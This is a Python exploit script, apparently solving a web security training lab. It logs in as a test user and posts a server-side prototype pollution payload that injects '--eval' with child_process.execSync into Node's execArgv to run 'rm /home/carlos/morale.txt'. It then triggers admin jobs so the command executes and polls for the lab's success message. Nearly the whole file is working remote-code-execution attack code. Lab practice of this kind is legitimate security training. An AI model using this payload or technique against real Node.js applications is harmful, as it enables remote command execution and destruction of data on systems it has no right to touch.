import requests
import sys
import urllib3
import time
from bs4 import BeautifulSoup
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)
proxies = {'http': 'http://127.0.0.1:8080', 'https': 'http://127.0.0.1:8080'}

def get_csrf_token(s, url):
    r = s.get(url, verify=False, proxies=proxies)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "csrf"})
    if token:
        return token["value"]
    return None

def login(s, url, username, password):
    login_page = url + "/login"
    csrf = get_csrf_token(s, login_page)
    data = {"csrf": csrf,"username": username, "password": password}
    if csrf:
        data["csrf"] = csrf
        r = s.post(login_page, json=data, verify=False, proxies=proxies, timeout=10)
        if f"Your username is: {username}" in r.text:
            return True
    return False

def session_id(s, url):
    r = s.get(url + "/my-account?id=wiener", verify=False, proxies=proxies)
    soup = BeautifulSoup(r.text, "html.parser")
    token = soup.find("input", {"name": "sessionId"})
    if token:
        session = token.get("value")
        return session
    print("sessionId input not found")
    return None

def pollute(s, url):
    session = session_id(s, url)
    data = {"address_line_1":"Wiener HQ","address_line_2":"One Wiener Way","city":"Wienerville","postcode":"BU1 1RP","country":"UK","sessionId":f"{session}","__proto__": {"execArgv":["--eval=require('child_process').execSync('rm /home/carlos/morale.txt')"]}}
    r = s.post(url + "/my-account/change-address", verify=False, json=data, proxies=proxies, timeout=10)
    print("[*] Performing prototype pollution to delete morale.txt") 
    return True 

def run_job(s,url):
    job_url = url + "/admin/jobs"
    login_page = url + "/login"
    csrf = get_csrf_token(s, login_page)
    session = session_id(s, url)
    data = {"csrf": csrf, "sessionId": session, "tasks": ["db-cleanup", "fs-cleanup"]}  
    r = s.post(job_url, json=data, proxies=proxies, verify=False)
    return True      

def check_solved(s, url, retries=5, delay=1.5):
    for attempt in range(retries):
        r = s.get(url + "/", verify=False, proxies=proxies, timeout=10)
        if "Congratulations" in r.text:
            print("[+] Lab solved!")
            return True
        if attempt < retries - 1:
            time.sleep(delay)
    print("[-] Lab not solved yet")
    return False 

def main():
    if len(sys.argv) != 2:
        print(f"[+] Usage: {sys.argv[0]} <URL>")
        sys.exit(0)

    url = sys.argv[1].strip().rstrip("/")
    s = requests.Session()

    if not login(s, url, "wiener", "peter"):
        print("[-] Login failed")
        return False
    print("[+] Logged in as wiener")

    pollute(s, url)
    run_job(s, url)
    check_solved(s, url)

if __name__ == "__main__":
    main()